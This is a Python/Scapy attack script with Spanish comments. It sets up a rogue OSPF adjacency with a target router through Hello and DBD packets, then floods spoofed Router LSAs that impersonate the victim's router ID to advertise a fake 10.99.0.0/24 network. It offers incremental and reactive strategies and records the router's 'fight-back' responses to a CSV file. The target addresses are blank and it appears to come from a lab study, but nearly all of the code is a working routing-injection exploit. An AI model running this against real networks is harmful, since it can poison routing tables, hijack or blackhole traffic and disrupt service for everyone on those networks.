#!/usr/bin/env python3

from scapy.all import *
from scapy.contrib.ospf import *
import time
import threading
import sys
import hashlib
from datetime import datetime
import csv
import os

# =====================
# CONFIGURACIÓN
# =====================

ATTACKER_IP = ""
ATTACKER_RID = ""

TARGET_IP = ""
TARGET_RID = ""

AREA = "0.0.0.0"
INTERFACE = "Ethernet 4"

FAKE_NET_1 = "10.99.0.0"
FAKE_NET_MASK = "255.255.255.0"
FAKE_METRIC = 1

HELLO_INTERVAL = 10      # segundos entre Hellos (debe coincidir con el router)

# =====================
# DEDUPLICACIÓN
# =====================

# Ventana de tiempo: paquetes del mismo origen+tipo+payload
# que lleguen en menos de este umbral se descartan como duplicados
# de captura (artefacto del bridge virtual).
# 1ms es suficientemente holgado: ningún router OSPF genera dos
# mensajes distintos del mismo tipo en menos de 1ms.
DUPLICATE_THRESHOLD = 0.001  # segundos

# Última vez que se procesó cada clave (src_ip, ospf_type, payload_hash)
_last_seen: dict = {}
_dedup_lock = threading.Lock()


def is_duplicate(pkt, ospf_type: int) -> bool:
    """
    Devuelve True si el paquete debe descartarse por ser un duplicado
    de captura (misma fuente, mismo tipo OSPF, mismo payload,
    dentro de DUPLICATE_THRESHOLD).

    Usa un hash MD5 del payload raw para distinguir paquetes distintos
    que lleguen muy seguidos del mismo router.
    """
    src = pkt[IP].src if pkt.haslayer(IP) else "unknown"

    # Hash del payload completo (a partir de la capa IP inclusive)
    # para no descartar paquetes legítimos distintos que lleguen rápido
    try:
        raw_bytes = bytes(pkt[IP])
        payload_hash = hashlib.md5(raw_bytes).hexdigest()
    except Exception:
        payload_hash = "nohash"

    key = (src, ospf_type, payload_hash)
    now = time.monotonic()

    with _dedup_lock:
        last_time = _last_seen.get(key)
        if last_time is not None and (now - last_time) < DUPLICATE_THRESHOLD:
            # Actualizar timestamp para que ráfagas de >2 copias
            # también queden filtradas
            _last_seen[key] = now
            return True
        _last_seen[key] = now

    return False


def cleanup_dedup_cache():
    """
    Elimina entradas antiguas del cache de deduplicación para evitar
    crecimiento ilimitado en capturas largas.
    Se llama periódicamente desde un hilo daemon.
    """
    while is_running:
        time.sleep(30)
        cutoff = time.monotonic() - (DUPLICATE_THRESHOLD * 100)
        with _dedup_lock:
            stale = [k for k, t in _last_seen.items() if t < cutoff]
            for k in stale:
                del _last_seen[k]


# =====================
# CSV para guardar resultados
# =====================

CSV_FILE = "ospf_fightback_reactions.csv"

# =====================
# ESTADO GLOBAL
# =====================

is_running = False
neighbor_established = False

received_lsa_count = 0
received_hello_count = 0
received_dbd_count = 0
received_lsr_count = 0
received_lsack_count = 0
sent_lsa_count = 0
spf_trigger_count = 0
duplicate_count = 0          # duplicados de captura descartados
sent_hello_count = 0         # Hellos de keepalive enviados
sent_lsack_count = 0         # LSAcks enviados a la víctima

target_seq = 0x80000000
attacker_seq = 0x80000001

lock = threading.Lock()
csv_lock = threading.Lock()

# =====================
# PARSER OSPF ROBUSTO
# =====================

class OSPFParser:
    """Parser manual de OSPF - funciona incluso si Scapy falla"""

    OSPF_TYPE_HELLO = 1
    OSPF_TYPE_DBD   = 2
    OSPF_TYPE_LSR   = 3
    OSPF_TYPE_LSU   = 4
    OSPF_TYPE_LSACK = 5

    TYPE_NAMES = {
        1: "HELLO",
        2: "DBD",
        3: "LSR",
        4: "LSU",
        5: "LSAck"
    }

    @staticmethod
    def get_ospf_type(pkt):
        # Método 1: Scapy parseó OSPF_Hdr
        if pkt.haslayer(OSPF_Hdr):
            try:
                return pkt[OSPF_Hdr].type
            except Exception:
                pass

        # Método 2: Raw bytes
        if pkt.haslayer(Raw):
            try:
                data = pkt[Raw].load
                if len(data) >= 2:
                    byte0 = data[0]
                    ospf_type = (byte0 >> 4) & 0x0F
                    if 1 <= ospf_type <= 5:
                        return ospf_type
            except Exception:
                pass

        # Método 3: Payload de la capa IP
        if pkt.haslayer(IP):
            try:
                ip_payload = bytes(pkt[IP].payload)
                if len(ip_payload) >= 2:
                    byte0 = ip_payload[0]
                    ospf_type = (byte0 >> 4) & 0x0F
                    if 1 <= ospf_type <= 5:
                        return ospf_type
            except Exception:
                pass

        return None

    @staticmethod
    def get_type_name(ospf_type):
        return OSPFParser.TYPE_NAMES.get(ospf_type, f"UNKNOWN({ospf_type})")

    @staticmethod
    def extract_lsa_seq(pkt):
        try:
            if pkt.haslayer(OSPF_LSUpd):
                lsu = pkt[OSPF_LSUpd]
                if hasattr(lsu, 'lsalist') and lsu.lsalist:
                    for lsa in lsu.lsalist:
                        if hasattr(lsa, 'seq'):
                            return lsa.seq
        except Exception:
            pass
        return None

# =====================
# LISTENER v5 - CON DEDUPLICACIÓN
# =====================

def listener_v5(pkt):
    """
    Listener con filtro de duplicados de captura.

    Antes de procesar cualquier paquete comprueba si es un duplicado
    generado por el bridge virtual (mismo frame capturado dos veces
    en <1ms). Si lo es, incrementa duplicate_count y retorna.
    """
    global neighbor_established, received_lsa_count, received_hello_count
    global received_dbd_count, received_lsr_count, received_lsack_count
    global target_seq, spf_trigger_count, duplicate_count

    if not pkt.haslayer(IP):
        return

    if pkt[IP].proto != 89:
        return

    if pkt[IP].src != TARGET_IP:
        return

    ospf_type = OSPFParser.get_ospf_type(pkt)
    if ospf_type is None:
        return

    # ── FILTRO DE DUPLICADOS ──────────────────────────────────────────
    if is_duplicate(pkt, ospf_type):
        duplicate_count += 1
        # Log silencioso; descomenta la línea siguiente para debugging:
        # log_event(f"Duplicado descartado (tipo={ospf_type}) #{duplicate_count}", "[DEDUP]")
        return
    # ─────────────────────────────────────────────────────────────────

    type_name = OSPFParser.get_type_name(ospf_type)

    try:
        if ospf_type == 1:      # HELLO
            received_hello_count += 1
            if not neighbor_established:
                neighbor_established = True
                log_event(
                    f"✓ HELLO #{received_hello_count} recibido - ADYACENCIA ESTABLECIDA",
                    "[HELLO]"
                )

        elif ospf_type == 2:    # DBD
            received_dbd_count += 1
            log_event(f"DBD #{received_dbd_count} recibido", "[DBD]")

        elif ospf_type == 3:    # LSR
            received_lsr_count += 1
            log_event(f"LSR #{received_lsr_count} recibido", "[LSR]")

        elif ospf_type == 4:    # LSU
            received_lsa_count += 1
            lsa_seq = OSPFParser.extract_lsa_seq(pkt)

            if lsa_seq:
                with lock:
                    target_seq = lsa_seq
                log_event(
                    f"LSU #{received_lsa_count} recibido | target_seq={hex(lsa_seq)}",
                    "[LSU]"
                )
                spf_trigger_count += 1
            else:
                log_event(f"LSU #{received_lsa_count} recibido (sin seq)", "[LSU]")

            # Acusar recibo siempre, independientemente de si extraímos seq
            send_lsack(pkt)

        elif ospf_type == 5:    # LSAck
            received_lsack_count += 1
            spf_trigger_count += 1
            log_event(f"LSAck #{received_lsack_count} recibido", "[LSAck]")

        else:
            log_event(f"Tipo OSPF desconocido: {ospf_type}", "[UNKNOWN]")

    except Exception as e:
        log_event(f"Error parsing: {str(e)}", "[ERROR]")


def start_listener_v5():
    log_event("Listener v5 iniciado (deduplicación activa)", "[LISTENER]")
    sniff(
        iface=INTERFACE,
        filter="proto 89",
        prn=listener_v5,
        store=False,
        stop_filter=lambda p: not is_running
    )

# =====================
# UTILIDADES
# =====================

def init_csv():
    if os.path.exists(CSV_FILE):
        os.remove(CSV_FILE)
    with open(CSV_FILE, 'w', newline='') as f:
        writer = csv.writer(f)
        writer.writerow(['timestamp', 'type', 'response_num',
                         'target_seq', 'attacker_seq', 'rate'])


def save_reaction_to_csv(timestamp, response_num, target_seq_hex, attacker_seq_hex, rate):
    with csv_lock:
        with open(CSV_FILE, 'a', newline='') as f:
            writer = csv.writer(f)
            writer.writerow([
                timestamp, 'REACTION', response_num,
                target_seq_hex, attacker_seq_hex, f"{rate:.2f}"
            ])


def save_statistics_to_csv():
    with csv_lock:
        with open(CSV_FILE, 'a', newline='') as f:
            writer = csv.writer(f)
            writer.writerow([])
            writer.writerow(['STATISTICS', '', '', '', '', ''])
            writer.writerow(['received_hello',    received_hello_count,  '', '', '', ''])
            writer.writerow(['received_dbd',      received_dbd_count,    '', '', '', ''])
            writer.writerow(['received_lsr',      received_lsr_count,    '', '', '', ''])
            writer.writerow(['received_lsu',      received_lsa_count,    '', '', '', ''])
            writer.writerow(['received_lsack',    received_lsack_count,  '', '', '', ''])
            writer.writerow(['sent_lsa',          sent_lsa_count,        '', '', '', ''])
            writer.writerow(['sent_hello_keepalive', sent_hello_count,   '', '', '', ''])
            writer.writerow(['sent_lsack',         sent_lsack_count,     '', '', '', ''])
            writer.writerow(['spf_triggers',      spf_trigger_count,     '', '', '', ''])
            writer.writerow(['duplicates_dropped', duplicate_count,      '', '', '', ''])  # ← NUEVO


def log_event(msg, level="[*]"):
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"{level} [{ts}] {msg}")


def send_packet(packet, delay=0.01):
    try:
        sendp(packet, iface=INTERFACE, verbose=0)
        if delay > 0:
            time.sleep(delay)
    except Exception as e:
        log_event(f"Error enviando: {e}", "[ERROR]")


def increment_seq(seq):
    if seq >= 0xFFFFFFFF - 1:
        return 0x80000000
    return seq + 1

# =====================
# FASES DE ATAQUE
# =====================

def send_lsack(lsu_pkt):
    """
    Envía un LSAck en respuesta a un LSU de la víctima.

    RFC 2328 §13.5: el LSAck lleva SOLO las cabeceras LSA (20 bytes cada una),
    sin el cuerpo del LSA.

    Error habitual con Scapy: pasar objetos LSA completos a OSPF_LSAck hace que
    Scapy serialice basura (Type=252, Length=5...). La solución es extraer los
    20 bytes raw de cabecera de cada LSA y parsearlos como OSPF_LSA_Hdr antes
    de pasarlos al campo lsaheaders.

    Los 20 bytes de cabecera LSA (RFC 2328 §A.4.1):
      2  LS Age
      1  Options
      1  LS Type
      4  Link State ID
      4  Advertising Router
      4  LS Sequence Number
      2  LS Checksum
      2  Length
    """
    global sent_lsack_count

    try:
        headers = []

        if lsu_pkt.haslayer(OSPF_LSUpd):
            lsu = lsu_pkt[OSPF_LSUpd]
            if hasattr(lsu, 'lsalist') and lsu.lsalist:
                for lsa in lsu.lsalist:
                    # Serializar el LSA completo a bytes y coger solo
                    # los primeros 20 (cabecera) → parsear como OSPF_LSA_Hdr
                    raw_hdr = bytes(lsa)[:20]
                    if len(raw_hdr) == 20:
                        headers.append(OSPF_LSA_Hdr(raw_hdr))

        if not headers:
            return

        dst_ip  = lsu_pkt[IP].src
        dst_mac = lsu_pkt[Ether].src if lsu_pkt.haslayer(Ether) else 'ff:ff:ff:ff:ff:ff'

        ack = (
            Ether(dst=dst_mac) /
            IP(src=ATTACKER_IP, dst=dst_ip, proto=89) /
            OSPF_Hdr(src=ATTACKER_IP, area=AREA) /
            OSPF_LSAck(lsaheaders=headers)
        )
        send_packet(ack, delay=0)
        sent_lsack_count += 1
        log_event(f"LSAck #{sent_lsack_count} enviado → {dst_ip} "
                  f"({len(headers)} cabecera(s))", "[LSACK]")

    except Exception as e:
        log_event(f"Error enviando LSAck: {e}", "[ERROR]")


def hello_keepalive_loop():
    """
    Envía Hellos periódicos cada HELLO_INTERVAL segundos para mantener
    la adyacencia viva durante todo el ataque.

    El campo 'neighbors' incluye el RID de la víctima para confirmar
    el estado 2-Way y evitar que reinicie el proceso de adyacencia.
    """
    global sent_hello_count

    # Pequeño delay inicial para no solapar con el Hello de setup
    time.sleep(HELLO_INTERVAL)

    while is_running:
        hello = (
            Ether(dst='01:00:5e:00:00:05') /
            IP(src=ATTACKER_IP, dst='224.0.0.5', ttl=1, proto=89) /
            OSPF_Hdr(src=ATTACKER_IP, area=AREA) /
            OSPF_Hello(
                mask='255.255.255.0',
                hellointerval=HELLO_INTERVAL,
                options=0x02,
                prio=1,
                deadinterval=40,
                router=ATTACKER_RID,
                backup='0.0.0.0',
                neighbors=[TARGET_RID]
            )
        )
        send_packet(hello, delay=0)
        sent_hello_count += 1
        log_event(f"Hello keepalive #{sent_hello_count} enviado", "[HELLO]")
        time.sleep(HELLO_INTERVAL)


def send_hello():
    hello = (
        Ether(dst='01:00:5e:00:00:05') /
        IP(src=ATTACKER_IP, dst='224.0.0.5', ttl=1, proto=89) /
        OSPF_Hdr(src=ATTACKER_IP, area=AREA) /
        OSPF_Hello(
            mask='255.255.255.0',
            hellointerval=10,
            options=0x02,
            prio=1,
            deadinterval=40,
            router=ATTACKER_RID,
            backup='0.0.0.0',
            neighbors=[TARGET_RID]
        )
    )
    send_packet(hello, delay=1)
    log_event("OSPF Hello enviado", "[HELLO]")


def send_dbd_sequence():
    for flags, ddseq in [(7, 1), (3, 2), (1, 3)]:
        dbd = (
            Ether(dst='01:00:5e:00:00:05') /
            IP(src=ATTACKER_IP, dst='224.0.0.5', ttl=1, proto=89) /
            OSPF_Hdr(src=ATTACKER_IP, area=AREA) /
            OSPF_DBDesc(options=2, dbdescr=flags, ddseq=ddseq)
        )
        send_packet(dbd, delay=0.3)
    log_event("DBD Secuencia completa enviada", "[DBD]")
    time.sleep(1)


class LSAInjector:
    def __init__(self, attacker_ip, attacker_rid, target_rid, area):
        self.attacker_ip  = attacker_ip
        self.attacker_rid = attacker_rid
        self.target_rid   = target_rid
        self.area         = area
        self.seq          = 0x80000001

    def send_router_lsa(self, seq, suplantar_target=False):
        rid = self.target_rid if suplantar_target else self.attacker_rid

        lsa = OSPF_Router_LSA(
            id=rid, adrouter=rid, seq=seq, flags=0x00, linkcount=2,
            linklist=[
                OSPF_Link(id=FAKE_NET_1,        data=FAKE_NET_MASK,    type=3, metric=FAKE_METRIC),
                OSPF_Link(id="192.168.100.0",   data="255.255.255.0",  type=1, metric=10),
            ]
        )
        packet = (
            Ether(dst="01:00:5e:00:00:05") /
            IP(src=self.attacker_ip, dst="224.0.0.5", proto=89) /
            OSPF_Hdr(src=self.attacker_ip, area=self.area) /
            OSPF_LSUpd(lsalist=[lsa], lsacount=1)
        )
        send_packet(packet, delay=0)

        global sent_lsa_count
        sent_lsa_count += 1
        log_event(f"LSA #{sent_lsa_count} enviado | seq={hex(seq)}", "[ATTACK]")
        return seq


injector = LSAInjector(ATTACKER_IP, ATTACKER_RID, TARGET_RID, AREA)

# =====================
# ESTRATEGIAS
# =====================

def attack_strategy_3_reactive(duration=120):
    global is_running, target_seq

    log_event("ESTRATEGIA 3: Ataque Reactivo", "[STRATEGY]")

    seq = 0x80000001
    last_target_seq = 0x80000000
    start = time.time()
    count = 0

    print("\n" + "="*70)
    print("[ESPERANDO PAQUETES DEL ROUTER VÍCTIMA...]")
    print("="*70 + "\n")

    while (time.time() - start) < duration and is_running:
        with lock:
            if target_seq > last_target_seq:
                seq = increment_seq(target_seq)
                last_target_seq = target_seq

                injector.send_router_lsa(seq, suplantar_target=True)
                count += 1

                elapsed = time.time() - start
                pkt_rate = count / elapsed if elapsed > 0 else 0
                ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]

                log_event(
                    f"RESPUESTA #{count} | target={hex(target_seq)} → "
                    f"attacker={hex(seq)} | rate={pkt_rate:.2f}/s",
                    "[REACTION]"
                )
                save_reaction_to_csv(ts, count, hex(target_seq), hex(seq), pkt_rate)

        time.sleep(0.001)

    log_event("Ataque completado", "[COMPLETE]")


def attack_strategy_1_incremental(duration=120, rate=0.1):
    global is_running

    log_event("ESTRATEGIA 1: Ataque Incremental", "[STRATEGY]")

    seq = 0x80000001
    start = time.time()
    count = 0

    print("\n" + "="*70)
    print("[ENVIANDO LSAs CON DELAY...]")
    print("="*70 + "\n")

    while (time.time() - start) < duration and is_running:
        seq = increment_seq(seq)
        injector.send_router_lsa(seq, suplantar_target=True)
        count += 1

        if count % 10 == 0:
            elapsed = time.time() - start
            pkt_rate = count / elapsed if elapsed > 0 else 0
            log_event(
                f"Enviados: {count} | Seq: {hex(seq)} | Rate: {pkt_rate:.2f} pkt/s | "
                f"Recibidos: {received_lsa_count} LSU",
                "[PROGRESS]"
            )

        time.sleep(rate)

    log_event("Ataque completado", "[COMPLETE]")

# =====================
# ESTADÍSTICAS
# =====================

def print_statistics():
    save_statistics_to_csv()

    print("\n" + "="*70)
    print("  ESTADÍSTICAS DEL ATAQUE")
    print("="*70 + "\n")

    print("PAQUETES RECIBIDOS (únicos, sin duplicados):")
    print(f"  HELLO:  {received_hello_count}")
    print(f"  DBD:    {received_dbd_count}")
    print(f"  LSR:    {received_lsr_count}")
    print(f"  LSU:    {received_lsa_count}  ← CRÍTICO (listener)")
    print(f"  LSAck:  {received_lsack_count}")
    total_received = (received_hello_count + received_dbd_count +
                      received_lsr_count + received_lsa_count + received_lsack_count)
    print(f"  TOTAL:  {total_received}\n")

    print(f"DUPLICADOS DE CAPTURA DESCARTADOS: {duplicate_count}")
    if duplicate_count > 0:
        total_raw = total_received + duplicate_count
        ratio = duplicate_count / total_raw * 100
        print(f"  ({ratio:.1f}% del tráfico raw eran duplicados de bridge)\n")
    else:
        print()

    print("PAQUETES ENVIADOS:")
    print(f"  Hello keepalives: {sent_hello_count}")
    print(f"  LSAcks:           {sent_lsack_count}")
    print(f"  LSAs (ataque):    {sent_lsa_count}\n")

    print("EVENTOS:")
    print(f"  SPF triggers: {spf_trigger_count}\n")

    if received_lsa_count > 0:
        ratio = received_lsa_count / sent_lsa_count if sent_lsa_count > 0 else 0
        print(f"  Ratio enviado/recibido: {sent_lsa_count}/{received_lsa_count} = {ratio:.2f}")
    else:
        print("⚠️  LISTENER NO DETECTA LSU")
        print("   Pero el router SÍ está respondiendo (mira el seq en router)")

    print(f"="*70 + "\n")

# =====================
# MAIN
# =====================

def main():
    global is_running

    is_running = True

    init_csv()
    log_event(f"CSV inicializado: {CSV_FILE}", "[CSV]")
    log_event(f"Umbral de deduplicación: {DUPLICATE_THRESHOLD*1000:.0f}ms", "[DEDUP]")
    log_event(f"Hello keepalive cada {HELLO_INTERVAL}s", "[HELLO]")

    # Listener principal
    listener_thread = threading.Thread(target=start_listener_v5, daemon=True)
    listener_thread.start()

    # Hello keepalive periódico
    hello_thread = threading.Thread(target=hello_keepalive_loop, daemon=True)
    hello_thread.start()

    # Limpieza periódica del cache de deduplicación
    cleanup_thread = threading.Thread(target=cleanup_dedup_cache, daemon=True)
    cleanup_thread.start()

    time.sleep(0.5)

    try:
        log_event("Enviando HELLO para establecer adyacencia...", "[SETUP]")
        send_hello()
        time.sleep(2)

        log_event("Sincronizando base de datos (DBD)...", "[SETUP]")
        send_dbd_sequence()

        log_event("Adyacencia establecida. Listo para ataque.", "[SETUP]")

        print("\nEstrategias:")
        print("  1. Incremental (lento)")
        print("  2. Reactivo (RECOMENDADO)")

        choice = input("\nSelecciona (1-2): ").strip()
        print("\n" + "="*70 + "\n")

        if choice == "1":
            attack_strategy_1_incremental(duration=60, rate=0.1)
        elif choice == "2":
            attack_strategy_3_reactive(duration=60)
        else:
            print("Inválido")

        print_statistics()

    except KeyboardInterrupt:
        log_event("Ataque abortado", "[ABORT]")
        print_statistics()

    finally:
        is_running = False
        log_event("Finalizando...", "[EXIT]")
        time.sleep(1)


if __name__ == "__main__":
    main()